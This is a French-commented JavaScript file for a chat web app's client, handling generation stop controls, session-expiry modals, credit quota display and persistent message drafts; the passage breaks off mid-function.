/* =========================================================
   myLLM — Chat JS
   ========================================================= */

const csrfToken  = document.querySelector('meta[name="csrf-token"]')?.content || '';

const convId     = () => document.getElementById('convId').value;
const llmSelect  = document.getElementById('llmSelect');
const profileSel = document.getElementById('profileSelect');
const msgInput   = document.getElementById('msgInput');
const sendBtn    = document.getElementById('sendBtn');
const stopBtn    = document.getElementById('stopBtn');
const chatMsgs   = document.getElementById('chatMessages');
const fileInput  = document.getElementById('fileInput');
const fileChips  = document.getElementById('fileChips');
const inputBox   = document.getElementById('inputBox');
let pendingFiles = []; // [{token, name, type, previewUrl}]

// ---- Streams en arrière-plan ----
// convId (string) → { rawText, done, finalQuotaStatus, finalConversationCredits, el (DOM element), controller (AbortController) }
const activeStreams = new Map();
let visibleConvId = document.getElementById('convId')?.value || null;
const LOGIN_PATH = '/auth/login';

// Streams "courts" qui ne backgroundent pas (imagine, generate-html, generate-video).
// On les garde séparés d'activeStreams pour ne pas perturber switchConversation.
const inlineControllers = new Map(); // convId → { controller, done }

// Générations asynchrones en cours (file de jobs côté serveur) — survivent au
// changement de conversation ET au rechargement de page, contrairement aux deux
// maps ci-dessus. jobId (string) → état d'affichage (cf. attachJob).
const activeJobs = new Map();

// Conversation vocale : vrai tant qu'une boucle « écouter → envoyer → lire »
// tourne (cf. l'IIFE « Conversation vocale » en fin de fichier). Lu par
// submitForm pour marquer le message `voice_mode=1` — le serveur ajoute alors
// la consigne de réponse orale au system prompt.
let voiceModeActive = false;

/**
 * Hauteur réservée en haut d'écran (barre d'état / encoche) — 0 en navigateur.
 * Implémentation unique dans user-menu.js (chargé par toutes les pages) ; le
 * repli à 0 garde le chat fonctionnel si ce script venait à manquer.
 */
function safeAreaTop() {
    return typeof window.miaSafeAreaTop === 'function' ? window.miaSafeAreaTop() : 0;
}

/** Bascule l'UI envoi ↔ stop selon qu'un stream est actif sur la conv visible. */
function refreshSendStopUi() {
    if (!stopBtn) return;
    const cidStr = visibleConvId ? String(visibleConvId) : null;
    const bgState     = cidStr ? activeStreams.get(cidStr) : null;
    const inlineState = cidStr ? inlineControllers.get(cidStr) : null;
    let jobRunning = false;
    if (cidStr) {
        activeJobs.forEach((jobState) => {
            // Un job « passif » (suivi Gamma) n'occupe pas la conversation : le
            // composer reste utilisable, et son arrêt passe par le tiroir.
            if ((JOB_TYPES[jobState.type] || {}).passive === true) return;
            if (!jobState.done && String(jobState.convId) === cidStr) jobRunning = true;
        });
    }
    const streaming = !!(bgState && !bgState.done) || !!(inlineState && !inlineState.done) || jobRunning;
    stopBtn.style.display = streaming ? '' : 'none';
    sendBtn.style.display = streaming ? 'none' : '';
    // Création (image, page web…) dont l'arrêt est demandé : le serveur la
    // clôt dès qu'il le peut. Le bouton le montre au lieu de rester tel quel
    // — un clic sans effet visible est ce qui rendait le Stop déroutant.
    const stopping = streaming && jobStopping(cidStr);
    stopBtn.classList.toggle('is-stopping', stopping);
    stopBtn.disabled = stopping;
    stopBtn.setAttribute('aria-busy', stopping ? 'true' : 'false');
    stopBtn.title = stopping ? t('Arrêt en cours…') : t('Arrêter la génération');
}

/** Une création de la conversation attend-elle d'être arrêtée par le serveur ? */
function jobStopping(cidStr) {
    if (!cidStr) return false;
    let stopping = false;
    activeJobs.forEach((jobState) => {
        if (!jobState.done && jobState.stopping && String(jobState.convId) === cidStr) stopping = true;
    });
    return stopping;
}

/**
 * Demande d'arrêt au serveur. `seq` = dernier évènement du flux que l'écran
 * a montré : la réponse enregistrée s'arrête là (JobQueue::requestCancel).
 */
function postJobCancel(jobId, seq) {
    const body = new FormData();
    if (Number.isInteger(seq) && seq >= 0) body.append('seq', String(seq));
    return fetch(`/jobs/${jobId}/cancel`, {
        method: 'POST',
        headers: { 'X-CSRF-Token': csrfToken },
        body,
    }).catch(() => {})
        // Le tiroir des générations se relit : l'arrêt demandé l'en retire.
        .then(() => signalJobsChanged());
}

/**
 * Bouton Stop d'une réponse qui s'écrit CÔTÉ SERVEUR (job de chat).
 *
 * Le worker ne voit la demande d'arrêt qu'à sa prochaine lecture du flux du
 * modèle : une demi-seconde quand le texte coule, bien davantage pendant que
 * le modèle réfléchit ou qu'un outil travaille. L'écran attendait ce moment
 * et continuait d'écrire — le bouton semblait sans effet. Il s'arrête donc
 * TOUT DE SUITE : ce qui est arrivé s'affiche d'un coup, la réponse est
 * marquée interrompue, les lignes « en cours » disparaissent, Envoyer revient.
 * Le serveur reçoit le repère de ce qui a été montré (`seq`) et n'enregistre
 * que ce texte-là : la conversation rechargée est celle qu'on a vue s'arrêter.
 *
 * Le flux reste écouté en silence jusqu'à sa clôture (applyStoppedChatEvent) :
 * l'identifiant du message et les crédits arrivent avec la réponse
 * interrompue, et une réponse qui s'était terminée juste avant le clic (rien
 * à arrêter) est rendue en entier — c'est elle qui est enregistrée.
 */
function stopChatJobNow(state, cidStr) {
    if (!state || state.done || state.stopping) return false;
    // Déjà complète, elle finit de s'écrire : on la montre en entier.
    if (Array.isArray(state.held) && state.held.some((e) => e && e.done)) {
        window.MiaStream.stop(state.el);
        return true;
    }
    state.stopping = true;
    state.aborted = true;
    state.frozenText = state.rawText;
    state.lateText = '';
    state.held = null;
    postJobCancel(state.jobId, Number(state.lastSeq || 0));

    updateStreamingIndicator(cidStr, false);
    if (activeStreams.get(cidStr) === state) activeStreams.delete(cidStr);
    signalJobsChanged();
    state.done = true;
    // Conversation affichée seulement : ailleurs (tiroir des générations), la
    // bulle n'est pas à l'écran — le retour sur la conversation relit la
    // réponse enregistrée.
    if (state.el && cidStr === String(visibleConvId)) renderStoppedReply(state);
    // Hors de la pile du clic : la conversation vocale (« stop » pendant
    // qu'elle lit) reçoit la fin du tour comme avant, à la clôture du flux.
    state.turnEndSent = true;
    setTimeout(() => notifyChatTurnEnded(cidStr, { status: 'cancelled', jobId: state.jobId || null, msgId: null, hadError: false, errorTitle: '' }), 0);
    if (cidStr === String(visibleConvId)) {
        sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
        refreshSendStopUi();
        syncChoicePrompts();
    }
    return true;
}

/** Bulle d'une réponse arrêtée : texte reçu, marque d'interruption, plus rien « en cours ». */
function renderStoppedReply(state) {
    const el = state.el;
    el.querySelector('.stream-phase')?.remove();
    const marker = "\n\n" + t("*[Réponse interrompue par l'utilisateur]*");
    if (!state.rawText.endsWith(marker)) {
        state.rawText = (state.rawText || '').trimEnd() + marker;
    }
    el.dataset.raw = state.rawText;
    endLiveTrace(state);
    finalizeAssistantMessage(el);
}

/**
 * Plus rien « en cours » sous une réponse qui ne s'écrit plus (arrêtée,
 * interrompue, perdue) : lignes d'actions en cours et note d'avancement
 * retirées, plan figé — son icône ne tourne plus.
 */
function endLiveTrace(state) {
    const el = state && state.el;
    const body = el ? (el.closest('.msg-body') || el.parentElement) : null;
    if (state) state.running = [];
    if (!body) return;
    renderActionTrace(body, state.actions || [], []);
    renderProgressNote(body, '');
    if (state.plan) renderPlanCard(body, state.plan, false);
}

/**
 * Flux d'une réponse déjà arrêtée à l'écran (stopChatJobNow) : on n'affiche
 * plus le texte qui arrive, on attend la clôture.
 */
function applyStoppedChatEvent(state, cidStr, json) {
    if (json.job_end) {
        try { state.es?.close(); } catch (_e) {}
        signalJobsChanged();
        return;
    }
    const visible = cidStr === String(visibleConvId) && !!state.el;
    if (typeof json.chunk === 'string') {
        state.lateText += json.chunk;
        return;
    }
    // Image de l'outil image arrivée après le clic : elle existe et est
    // payée, la réponse enregistrée la garde avec tout son texte — l'écran
    // aussi (même règle que JobQueue::seenTextFromEvents).
    if (json.tool_image && json.tool_image.url) {
        state.lateText += '\n\n![' + t('Image générée') + '](' + json.tool_image.url + ')\n\n';
        state.hasToolImage = true;
        return;
    }
    // Réponse terminée avant que le serveur ne voie l'arrêt : elle est
    // enregistrée en entier, on la rend en entier.
    if (json.done) {
        state.rawText = (state.frozenText || '') + (state.lateText || '');
        state.stopping = false;
        state.aborted = false;
        if (visible) state.el.dataset.raw = state.rawText;
        applyChatStreamEvent(state, cidStr, json);
        return;
    }
    // Réponse interrompue, enregistrée : son identifiant et ses crédits.
    if (json.aborted) {
        if (json.msg_id && state.el) {
            state.el.dataset.messageId = String(json.msg_id);
            state.el.closest('.message')?.setAttribute('data-message-id', String(json.msg_id));
        }
        // Tables établies avant l'arrêt : elles existent, la puce et la ligne « Voir » suivent.
        if (json.tables && visible) window.MiaTables?.afterTurn(state.el.closest('.message'), json.tables);
        // Réponse avec une image : le serveur n'a rien coupé, l'écran rend
        // aussi ce qui est arrivé après le clic.
        if (state.hasToolImage && state.lateText && visible) {
            state.rawText = (state.frozenText || '') + state.lateText;
            renderStoppedReply(state);
        }
        if (visible) {
            applyQuotaStatus(json.quota_status || null);
            applyConversationCreditsTotal(json.conversation_credits_total ?? 0);
        }
        return;
    }
    // Carte d'approbation déposée entre le clic et l'arrêt : elle attend
    // vraiment (elle reviendrait au rechargement), on la montre.
    if (json.drive_confirm || json.drive_superseded || json.drive_card_update || json.auto_record) {
        applyChatStreamEvent(state, cidStr, {
            drive_confirm: json.drive_confirm, drive_superseded: json.drive_superseded,
            drive_card_update: json.drive_card_update, auto_record: json.auto_record,
        });
    }
}

/**
 * Bouton Stop d'une création (image, page web, carte, présentation…). Elle
 * ne s'arrête pas en un instant — un appel en cours chez le fournisseur va à
 * son terme : la bulle et le bouton disent que l'arrêt est demandé.
 */
function stopJobNow(state) {
    if (!state || state.done || state.stopping) return false;
    state.stopping = true;
    postJobCancel(state.id);
    if (jobIsVisible(state)) {
        const label = state.el?.querySelector('.stream-phase-label');
        if (label) label.textContent = t('Arrêt en cours…');
    }
    refreshSendStopUi();
    signalJobsChanged();
    return true;
}

/**
 * Arrête une génération désignée par son job, où qu'elle s'affiche : bouton
 * Stop, tiroir des générations, « stop » dit en conversation vocale.
 */
function stopJobById(jobId) {
    const key = String(jobId);
    for (const [cidStr, state] of activeStreams) {
        if (String(state.jobId || '') === key) return stopChatJobNow(state, cidStr);
    }
    const job = activeJobs.get(key);
    if (job) return stopJobNow(job);
    postJobCancel(key);
    return false;
}
window.miaStopJob = stopJobById;

/** Stoppe le stream actif (background ou inline) sur la conv visible, s'il existe. */
function abortVisibleStream() {
    if (!visibleConvId) return;
    const cidStr = String(visibleConvId);
    const bgState = activeStreams.get(cidStr);
    if (bgState && !bgState.done) {
        // Génération asynchrone : fermer l'EventSource n'arrêterait rien, la
        // demande d'arrêt passe par le serveur — l'écran, lui, s'arrête tout
        // de suite (stopChatJobNow).
        if (bgState.jobId) {
            stopChatJobNow(bgState, cidStr);
            return;
        }
        bgState.aborted = true;
        if (bgState.controller) {
            try { bgState.controller.abort(); } catch (_) {}
            return;
        }
    }
    const inlineState = inlineControllers.get(cidStr);
    if (inlineState && !inlineState.done && inlineState.controller) {
        inlineState.aborted = true;
        try { inlineState.controller.abort(); } catch (_) {}
        return;
    }
    // Génération asynchrone : le flux n'est qu'un spectateur. Fermer
    // l'EventSource n'arrêterait rien — l'arrêt se demande au serveur.
    for (const jobState of activeJobs.values()) {
        if (!jobState.done && !jobState.stopping && String(jobState.convId) === cidStr
            && (JOB_TYPES[jobState.type] || {}).passive !== true) {
            stopJobNow(jobState);
            return;
        }
    }
}

function toPath(url) {
    try {
        return new URL(String(url || ''), window.location.origin).pathname;
    } catch (_err) {
        return '';
    }
}

function isLoginPath(url) {
    return toPath(url) === LOGIN_PATH;
}

/**
 * Filtre l'URL de redirection : ne tolère que les chemins pointant vers
 * /auth/login (avec query string optionnelle). Tout le reste retombe sur
 * LOGIN_PATH par défaut, pour éviter d'envoyer l'utilisateur sur un endpoint
 * AJAX qui afficherait un JSON brut (ex. /auth/session-status renvoyé par
 * res.url quand la session expire pendant un check de session).
 */
function safeLoginUrl(url) {
    if (typeof url !== 'string' || url === '') return LOGIN_PATH;
    try {
        const u = new URL(url, window.location.origin);
        if (u.pathname === LOGIN_PATH) {
            return u.pathname + (u.search || '');
        }
    } catch (_) {
        /* URL invalide → fallback */
    }
    return LOGIN_PATH;
}

function redirectToLogin(loginUrl = LOGIN_PATH) {
    window.location.href = safeLoginUrl(loginUrl);
}

/**
 * Affiche une modale explicite « Session expirée » avec un bouton pour
 * retourner à la connexion. Idempotente : si la modale est déjà visible,
 * la fonction ne fait rien. Remplace l'ancien message d'erreur générique
 * qui bloquait l'utilisateur jusqu'à fermeture du navigateur.
 */
let __sessionExpiredShown = false;
function showSessionExpiredModal(loginUrl = LOGIN_PATH) {
    if (__sessionExpiredShown) return;
    __sessionExpiredShown = true;

    // Photographie le brouillon AVANT de neutraliser la saisie : le texte en
    // cours de frappe survit à la redirection (restauré par
    // restoreComposerDraft au retour). C'est LA raison d'être de la modale :
    // ne plus perdre un prompt tapé sur une session morte.
    let brouillonConserve = false;
    try { brouillonConserve = saveComposerDraft(); } catch (_e) {}

    // Désactive toute saisie en cours pour éviter que l'utilisateur tente
    // de renvoyer des requêtes qui échoueraient silencieusement.
    document.querySelectorAll('input, textarea, button, select').forEach(el => { el.disabled = true; });

    const REDIRECT_DELAY_S = 8;
    const overlay = document.createElement('div');
    overlay.className = 'session-expired-modal';
    overlay.setAttribute('role', 'alertdialog');
    overlay.setAttribute('aria-modal', 'true');
    overlay.innerHTML = `
        <div class="session-expired-box">
            <div class="session-expired-icon" aria-hidden="true">
                <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
            </div>
            <h2>Session expirée</h2>
            <p>Votre session a expiré ou vous n'êtes plus connecté. Reconnectez-vous pour reprendre là où vous en étiez.</p>
            ${brouillonConserve ? '<p class="session-expired-draft">✓ Votre message en cours d\'écriture est conservé : vous le retrouverez dans le champ de saisie après reconnexion.</p>' : ''}
            <button type="button" class="btn-primary session-expired-btn">
                <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M15 3h4a2 2 0 0 1 2 2v14a2 2 0 0 1-2 2h-4"/><polyline points="10 17 15 12 10 7"/><line x1="15" y1="12" x2="3" y2="12"/></svg>
                Se reconnecter
            </button>
            <div class="session-expired-countdown">Redirection automatique dans <span class="session-expired-count">${REDIRECT_DELAY_S}</span>&nbsp;s</div>
        </div>
    `;
    document.body.appendChild(overlay);

    const goLogin = () => redirectToLogin(loginUrl || LOGIN_PATH);

    // Compte à rebours visible, puis redirect auto si l'utilisateur ne clique pas.
    const countEl = overlay.querySelector('.session-expired-count');
    let remaining = REDIRECT_DELAY_S;
    const timer = setInterval(() => {
        remaining -= 1;
        if (countEl) countEl.textContent = String(Math.max(0, remaining));
        if (remaining <= 0) {
            clearInterval(timer);
            goLogin();
        }
    }, 1000);

    overlay.querySelector('.session-expired-btn').addEventListener('click', () => {
        clearInterval(timer);
        goLogin();
    });
}

function isExpiredSessionResponse(response) {
    if (!response) return false;
    if (response.status === 401) return true;
    if (response.redirected && isLoginPath(response.url)) return true;
    return isLoginPath(response.url);
}

/**
 * True si une chaîne (ligne SSE non parseable, réponse HTML, etc.) ressemble
 * à un redirect vers la page de login ou à une page HTML non authentifiée.
 * Permet de détecter une session qui expire AU MILIEU d'un flux SSE.
 */
function looksLikeAuthFailure(text) {
    if (typeof text !== 'string' || text === '') return false;
    const sample = text.slice(0, 400).toLowerCase();
    return sample.includes('/auth/login')
        || sample.includes('"session_expired"')
        || sample.includes('"authenticated":false')
        || (sample.includes('<html') && sample.includes('login'));
}

async function ensureSessionActive() {
    try {
        const res = await fetch('/auth/session-status', {
            method: 'GET',
            headers: {
                'Accept': 'application/json',
                'X-Requested-With': 'XMLHttpRequest',
            },
            cache: 'no-store',
            redirect: 'follow',
        });

        if (isExpiredSessionResponse(res)) {
            showSessionExpiredModal(res.url || LOGIN_PATH);
            return false;
        }

        const data = await res.json().catch(() => null);
        if (!res.ok || !data || data.authenticated !== true) {
            showSessionExpiredModal(data?.login_url || LOGIN_PATH);
            return false;
        }

        return true;
    } catch (_err) {
        showSessionExpiredModal(LOGIN_PATH);
        return false;
    }
}

async function fetchWithSessionGuard(input, init) {
    let res;
    try {
        res = await fetch(input, init);
    } catch (err) {
        // Erreur réseau brute : on laisse l'appelant décider (retry, message, etc.)
        throw err;
    }
    if (isExpiredSessionResponse(res)) {
        // Tente de lire le login_url depuis le JSON 401 renvoyé par AuthMiddleware.
        let loginUrl = res.url || LOGIN_PATH;
        try {
            const cloned = res.clone();
            const data = await cloned.json();
            if (data && typeof data.login_url === 'string') {
                loginUrl = data.login_url;
            }
        } catch (_) {
            /* réponse non-JSON : on garde l'URL par défaut */
        }
        showSessionExpiredModal(loginUrl);
        throw new Error('SESSION_EXPIRED');
    }
    return res;
}

// ---- Veille de session ----
// Détecte une session morte AVANT que l'utilisateur ne s'en aperçoive en
// tapant : vérification immédiate au retour sur l'onglet (LE moment critique —
// page ouverte depuis des heures, sessions purgées par un redéploiement) et
// toutes les 60 s onglet visible. Sur session expirée → modale explicative
// (brouillon photographié) puis page de connexion.
// Volontairement DISTINCT d'ensureSessionActive : ici, seule une réponse
// 401 / authenticated:false fait foi — une coupure réseau passagère ou un 5xx
// ne doit JAMAIS éjecter l'utilisateur pendant qu'il travaille.
(function initSessionWatchdog() {
    const CHECK_MS = 60000;
    let enCours = false;

    async function verifier() {
        if (__sessionExpiredShown || enCours || document.hidden) return;
        enCours = true;
        try {
            const res = await fetch('/auth/session-status', {
                headers: { 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest' },
                cache: 'no-store',
            });
            if (res.status === 401 || res.ok) {
                const data = await res.json().catch(() => null);
                if ((res.status === 401) || (data && data.authenticated === false)) {
                    showSessionExpiredModal(data?.login_url || LOGIN_PATH);
                }
            }
            // Autres statuts (5xx, proxy en vrac) : on ne conclut rien.
        } catch (_e) {
            /* réseau : silencieux — le prochain battement retentera */
        } finally {
            enCours = false;
        }
    }

    setInterval(verifier, CHECK_MS);
    document.addEventListener('visibilitychange', () => { if (!document.hidden) verifier(); });
})();

// Deux raisons de refus (CreditQuota::status → reason) : quota PERSONNEL ou
// budget IA de l'ORGANISATION. La modale porte un bloc par raison.
function showQuotaModal(reason) {
    const modal = document.getElementById('quotaModal');
    if (!modal) return;
    // `demo` : l'enveloppe d'un compte de démonstration est épuisée (le
    // serveur dit `quota`, CreditQuota::compose — handleQuotaExceededPayload
    // traduit avec le drapeau `demo` du statut).
    const wanted = reason === 'budget' ? 'budget' : (reason === 'demo' ? 'demo' : 'quota');
    modal.querySelectorAll('[data-quota-reason]').forEach(block => {
        block.hidden = block.dataset.quotaReason !== wanted;
    });
    // Démo : le geste principal est d'écrire (lien du bloc), pas de fermer.
    const closeBtn = document.getElementById('quotaModalClose');
    if (closeBtn) closeBtn.className = wanted === 'demo' ? 'btn-secondary' : 'btn-primary';
    modal.style.display = 'flex';
}

function formatInt(value) {
    return Number(value || 0).toLocaleString('fr-FR');
}

function applyConversationCreditsTotal(totalCredits) {
    const valueEl = document.getElementById('conversationCreditsValue');
    if (!valueEl) return;
    const safeTotal = Math.max(0, Math.round(Number(totalCredits || 0)));
    valueEl.textContent = formatInt(safeTotal);
    // Note masquée tant que la conversation n'a rien consommé (accueil épuré)
    const box = document.getElementById('conversationCreditsBox');
    if (box) box.style.display = safeTotal > 0 ? '' : 'none';
}

function costBadgeFromStars(stars) {
    const n = Math.max(0, Math.min(5, Number(stars || 0)));
    return n > 0 ? '€'.repeat(n) : '—';
}

function updateTopToolbarMeta({ modelLabel = null, modelCost = null, historyCount = null, modelLogo = null, modelCostTitle = null } = {}) {
    const modelEl = document.getElementById('topActiveModelLabel');
    const costEl  = document.getElementById('topActiveModelCost');
    const histEl  = document.getElementById('topHistoryCount');
    const logoEl  = document.getElementById('topActiveModelLogo');

    if (modelEl) {
        if (modelLabel !== null) {
            modelEl.textContent = modelLabel || '';
        } else {
            const selected = document.querySelector('#llmPickerList .llm-picker-item.active');
            if (selected?.dataset?.label) {
                modelEl.textContent = selected.dataset.label;
            }
        }
    }

    if (costEl) {
        const selected = document.querySelector('#llmPickerList .llm-picker-item.active');
        costEl.textContent = costBadgeFromStars(modelCost !== null ? modelCost : (selected?.dataset?.cost || 0));
        // Le coût en clair (≈ crédits par réponse), posé par le serveur sur
        // chaque modèle du sélecteur : mêmes chiffres partout.
        const title = modelCostTitle !== null ? modelCostTitle : (selected?.dataset?.costTitle || '');
        if (title) costEl.title = title;
    }

    if (logoEl) {
        if (modelLogo !== null) {
            logoEl.src = modelLogo || (window.LOGO_URL || '/assets/img/logo.png');
        } else {
            const selected = document.querySelector('#llmPickerList .llm-picker-item.active');
            logoEl.src = selected?.dataset?.logo || (window.LOGO_URL || '/assets/img/logo.png');
        }
    }

    if (histEl) {
        if (historyCount !== null) {
            histEl.textContent = String(Math.max(0, Number(historyCount || 0)));
        } else {
            const count = document.querySelectorAll('#chatMessages .message').length;
            histEl.textContent = String(count);
        }
    }
}

// Carte du compte REPLIÉE (user-account-trigger.php) : l'anneau de l'avatar
// dit la part de crédits restante, son infobulle le nom et les crédits. Mêmes
// valeurs que la barre et la mention, posées par applyQuotaStatus.
function syncAccountDockQuota(leftPct, color, creditText) {
    const dock = document.getElementById('userDock');
    if (!dock) return;
    if (leftPct !== null) {
        dock.style.setProperty('--quota-left', `${Math.max(0, Math.min(100, leftPct))}%`);
        dock.style.setProperty('--quota-color', color);
    }
    const wrap = dock.querySelector('.user-avatar-wrap');
    const name = dock.querySelector('.user-name');
    if (wrap && name && creditText) {
        const rest = (wrap.getAttribute('title') || '').split('\n').slice(1);
        wrap.setAttribute('title', [`${name.textContent.trim()} — ${creditText}`].concat(rest).join('\n'));
    }
}

function applyQuotaStatus(status) {
    if (!status || typeof status !== 'object') return;

    const remainingEl = document.getElementById('creditRemainingLabel');
    const breakdownEl = document.getElementById('creditBreakdownLabel');
    const quotaBar = document.getElementById('creditQuotaBar');

    // Budget IA de l'organisation atteint : la mention remplace les crédits
    // restants (aucun montant côté utilisateur), la barre du quota reste telle quelle.
    if (status.reason === 'budget') {
        if (remainingEl) {
            remainingEl.textContent = t('Service IA suspendu');
            remainingEl.style.color = '#ef4444';
        }
        if (breakdownEl) breakdownEl.textContent = '';
        if (quotaBar) quotaBar.style.background = '#ef4444';
        syncAccountDockQuota(null, '', t('Service IA suspendu'));
        const dock = document.getElementById('userDock');
        if (dock && dock.classList.contains('has-quota')) dock.style.setProperty('--quota-color', '#ef4444');
        return;
    }

    const isDemo = status.demo === true;
    syncDemoEndedBanner(isDemo && status.reason === 'quota');
    const hasQuota = status.quota_max !== null;
    const used = Number(status.used || 0);
    const quotaMax = hasQuota ? Number(status.quota_max || 0) : 0;
    const remaining = hasQuota ? Math.max(0, quotaMax - used) : null;
    const pct = hasQuota
        ? (quotaMax > 0
            ? Math.max(0, Math.min(100, Number(status.percent || Math.round((used / quotaMax) * 100))))
            : 100)
        : 0;

    if (remainingEl) {
        if (!hasQuota) {
            remainingEl.textContent = t('Illimité');
            remainingEl.style.color = 'var(--text-muted)';
        } else if (remaining <= 0) {
            remainingEl.textContent = isDemo ? t('Démo terminée') : t('Quota épuisé');
            remainingEl.style.color = '#ef4444';
        } else {
            remainingEl.textContent = isDemo
                ? t('{n} crédits de démo restants', { n: formatInt(remaining) })
                : t('{n} crédits restants', { n: formatInt(remaining) });
            remainingEl.style.color = pct >= 70 ? '#f59e0b' : 'var(--text-muted)';
        }
    }

    if (breakdownEl) {
        breakdownEl.textContent = (hasQuota && remaining > 0)
            ? (isDemo ? ' ' + t('sur {max}', { max: formatInt(quotaMax) }) : ` / ${formatInt(quotaMax)}`)
            : '';
    }

    const barColor = pct >= 90 ? '#ef4444' : (pct >= 70 ? '#f59e0b' : 'var(--accent)');
    if (quotaBar) {
        quotaBar.style.width = `${Math.max(0, 100 - pct)}%`;
        quotaBar.style.background = barColor;
    }
    syncAccountDockQuota(hasQuota ? 100 - pct : null, barColor, remainingEl ? remainingEl.textContent.trim() : '');

}

function handleQuotaExceededPayload(payload) {
    if (!payload || payload.quota_exceeded !== true) return false;
    const status = payload.quota_status || null;
    applyQuotaStatus(status);
    const reason = status ? status.reason : null;
    showQuotaModal(status && status.demo === true && reason === 'quota' ? 'demo' : reason);
    return true;
}

// Bandeau « démo terminée » au-dessus de la zone de saisie : rendu par le
// serveur quand l'enveloppe est déjà épuisée au chargement, montré ici dès
// qu'elle s'épuise en cours de conversation. Les conversations restent
// lisibles ; seul l'envoi est refusé (fenêtre de quota).
function syncDemoEndedBanner(ended) {
    const banner = document.getElementById('demoEndedBanner');
    if (banner) banner.hidden = !ended;
}

// Placeholder compact sur mobile (évite un placeholder tronqué — et le
// glisser-déposer de fichiers qu'il mentionne n'existe pas au doigt).
if (msgInput && window.matchMedia('(max-width: 768px)').matches) {
    msgInput.placeholder = t('Envoyer un message…');
}

// ---- Brouillon persistant du composer (localStorage) ----
// Un prompt tapé ne doit JAMAIS être perdu : session expirée pendant la
// frappe, rechargement, fermeture d'onglet. Sauvegarde debouncée par
// conversation, restauration à l'ouverture et au changement de conversation,
// purge quand le serveur a ACCEPTÉ le message (job créé) — pas avant : un
// envoi qui échoue doit laisser le brouillon en place.
// Clé par utilisateur (navigateur partagé = pas de fuite), même patron que
// connectorPrefs/toolPrefs.
const DRAFT_STORE_KEY   = 'composerDrafts:' + (window.CURRENT_USER_ID ?? 'anon');
const DRAFT_MAX_LEN     = 24000; // borne dure par brouillon
const DRAFT_MAX_ENTRIES = 20;    // conversations les plus récentes seulement

function draftConvKey() {
    const cid = document.getElementById('convId')?.value || '';
    return cid !== '' ? String(cid) : 'draft';
}

function readDraftStore() {
    try {
        const data = JSON.parse(localStorage.getItem(DRAFT_STORE_KEY) || '{}');
        return (data && typeof data === 'object' && !Array.isArray(data)) ? data : {};
    } catch (_e) { return {}; }
}

function writeDraftStore(store) {
    try {
        const keys = Object.keys(store);
        if (keys.length > DRAFT_MAX_ENTRIES) {
            keys.sort((a, b) => (store[a]?.ts || 0) - (store[b]?.ts || 0))
                .slice(0, keys.length - DRAFT_MAX_ENTRIES)
                .forEach(k => delete store[k]);
        }
        localStorage.setItem(DRAFT_STORE_KEY, JSON.stringify(store));
    } catch (_e) { /* navigation privée / quota plein : best-effort, jamais d'erreur */ }
}

/** Écrit `text` sous la conversation courante. Texte vide = brouillon effacé. */
function commitComposerDraft(text) {
    clearTimeout(draftSaveTimer);
    const store = readDraftStore();
    const key = draftConvKey();
    if (typeof text !== 'string' || text.trim() === '') {
        if (store[key] === undefined) { return false; }
        delete store[key];
        writeDraftStore(store);
        return false;
    }
    store[key] = { text: text.slice(0, DRAFT_MAX_LEN), ts: Date.now() };
    writeDraftStore(store);
    return true;
}

/** Photographie le champ de saisie. Renvoie true si un brouillon est conservé. */
function saveComposerDraft() {
    return msgInput ? commitComposerDraft(msgInput.value) : false;
}

/** Purge après acceptation serveur — la clé conv ET la clé « draft » : un envoi
 *  depuis l'accueil vient de créer la conversation, c'est le même texte. */
function clearComposerDraft() {
    const store = readDraftStore();
    const key = draftConvKey();
    if (store[key] === undefined && store.draft === undefined) return;
    delete store[key];
    delete store.draft;
    writeDraftStore(store);
}

/** Restaure le brouillon de la conversation affichée — champ vide seulement,
 *  une saisie en cours ne s'écrase pas. */
function restoreComposerDraft() {
    if (!msgInput || msgInput.value.trim() !== '') return;
    const entry = readDraftStore()[draftConvKey()];
    if (!entry || typeof entry.text !== 'string' || entry.text.trim() === '') return;
    msgInput.value = entry.text;
    // Rejoue l'évènement : auto-resize + activation du bouton Envoyer.
    msgInput.dispatchEvent(new Event('input', { bubbles: true }));
}

let draftSaveTimer = null;
msgInput?.addEventListener('input', () => {
    clearTimeout(draftSaveTimer);
    draftSaveTimer = setTimeout(saveComposerDraft, 400);
});
// Départ de page : le débounce peut avoir 400 ms de retard sur la frappe.
window.addEventListener('pagehide', saveComposerDraft);
restoreComposerDraft();

// ---- Auto-resize textarea ----
// Plafond : 200 px sur ordinateur ; sur téléphone, celui de la feuille de
// style (~40 % de l'écran) — la zone de saisie y grandit davantage.
const COMPOSER_MOBILE = window.matchMedia('(max-width: 768px)');
function composerMaxHeight() {
    if (!COMPOSER_MOBILE.matches) return 200;
    const max = parseFloat(getComputedStyle(msgInput).maxHeight);
    return Number.isFinite(max) && max > 0 ? max : 200;
}
msgInput?.addEventListener('input', () => {
    msgInput.style.height = 'auto';
    msgInput.style.height = Math.min(msgInput.scrollHeight, composerMaxHeight()) + 'px';
    sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
});

// Envoi au clavier, selon la touche choisie dans Réglages → Affichage
// (data-send-key sur #msgInput, posé par le serveur) :
//   enter      Entrée envoie, Maj+Entrée va à la ligne (défaut) ;
//   mod_enter  Ctrl+Entrée ou ⌘+Entrée envoie, Entrée va à la ligne.
// Jamais pendant une composition de saisie (japonais, chinois, accents morts) :
// l'Entrée qui VALIDE un caractère composé n'est pas un envoi.
function isSendKeystroke(e, mode) {
    if (e.key !== 'Enter' || e.isComposing || e.keyCode === 229) return false;
    if (mode === 'mod_enter') return !!(e.ctrlKey || e.metaKey) && !e.shiftKey;
    return !e.shiftKey;
}

msgInput?.addEventListener('keydown', e => {
    if (isSendKeystroke(e, msgInput.dataset.sendKey || 'enter')) {
        e.preventDefault();
        if (!sendBtn.disabled) submitForm();
    }
});

// Le bouton Envoyer annonce le raccourci en vigueur (⌘ sur Mac).
(function labelSendShortcut() {
    if (!msgInput || !sendBtn) return;
    const mac = /Mac|iPhone|iPad/.test(navigator.platform || navigator.userAgent || '');
    if (msgInput.dataset.sendKey !== 'mod_enter') sendBtn.title = t('Envoyer (Entrée)');
